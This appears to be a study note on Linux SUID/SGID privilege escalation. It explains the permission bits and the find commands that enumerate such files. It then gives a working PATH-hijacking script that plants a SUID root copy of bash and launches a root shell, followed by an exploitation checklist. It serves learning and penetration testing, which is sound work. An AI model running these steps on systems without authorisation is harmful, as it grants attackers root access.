# SUID / SGID Privilege Escalation

## What they are

**SUID (Set User ID)** — a special permission bit that makes an executable run
with the privileges of its **owner**, not the user who launched it. A binary
owned by root with SUID set runs as root, no matter who executes it.

**SGID (Set Group ID)** — same idea, but the process runs with the privileges
of the file's **group**.

## Permission bits

The special bits sit in a 4th (leading) octal digit, in front of the usual
owner/group/other triads:

| Bit | Value | Meaning |
|-----|-------|---------|
| SUID | 4 | run as file owner |
| SGID | 2 | run as file group |
| Sticky | 1 | restrict deletion in a dir |

Symbolic representation (shown by `ls -l`):

```
-rwsr-xr-x   SUID set on owner  (the 's' replaces the owner's 'x')
-rwxr-sr-x   SGID set on group  (the 's' replaces the group's 'x')
```

Note the case of the special char:
- lowercase `s` → special bit set **and** execute bit set (normal case).
- uppercase `S` → special bit set but execute bit **not** set.

## Finding SUID / SGID files

`-perm` needs a leading `-` to mean "at least these bits are set". Without it,
`-perm 4000` matches an *exact* permission of `4000`, which almost never exists.

```bash
# SUID files
find / -perm -4000 -type f 2>/dev/null

# SGID files
find / -perm -2000 -type f 2>/dev/null

# SUID OR SGID  (/6000 = any of these bits set)
find / -perm /6000 -type f 2>/dev/null

# with details (owner, size, path) — useful for spotting non-default binaries
find / -perm -4000 -exec ls -l {} \; 2>/dev/null
```

Focus on binaries that are **not** standard system defaults (e.g. custom
binaries under `/bin`, `/usr/local/bin`, or a user's home).

## Why they matter for privesc

If a SUID-root binary can be made to do something on our behalf — run another
program, read/write a file, spawn a shell — we inherit **root**. Common
exploitable patterns:

1. **PATH hijacking** — the binary calls another program by **bare name**
   (e.g. `cat` instead of `/bin/cat`). We prepend a writable dir to `$PATH`
   and drop a malicious executable with that name; it runs as root.
   ```bash
   cat > /tmp/cat <<'EOF'
   #!/bin/bash
   cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash
   EOF
   chmod +x /tmp/cat
   export PATH=/tmp:$PATH
   /path/to/suid_binary      # triggers our /tmp/cat as root
   /tmp/rootbash -p          # root shell
   ```

2. **Command injection / unsafe arguments** — the binary calls a program with
   a full path but passes attacker-controlled input unsafely, allowing a shell
   escape.

3. **Known GTFOBins tricks** — many standard binaries (find, vim, less, nmap,
   python, etc.) have documented ways to spawn a shell or read files when they
   carry the SUID bit. Always check **https://gtfobins.github.io** for the exact
   binary.

## Getting the root shell

A SUID-root copy of bash does **not** give root by default — bash drops
privileges on startup unless you pass `-p`:

```bash
/tmp/rootbash -p
id            # confirm: euid=0(root)
```

## Quick checklist

- [ ] Enumerate: `find / -perm -4000 -type f 2>/dev/null`
- [ ] Identify non-default / custom SUID binaries
- [ ] Inspect: `strings <binary>`, `ltrace`/`strace`, look for bare-name calls
- [ ] Check GTFOBins for the binary name
- [ ] Exploit (PATH hijack / arg injection / GTFOBins method)
- [ ] Spawn shell with `-p`, confirm `euid=0`
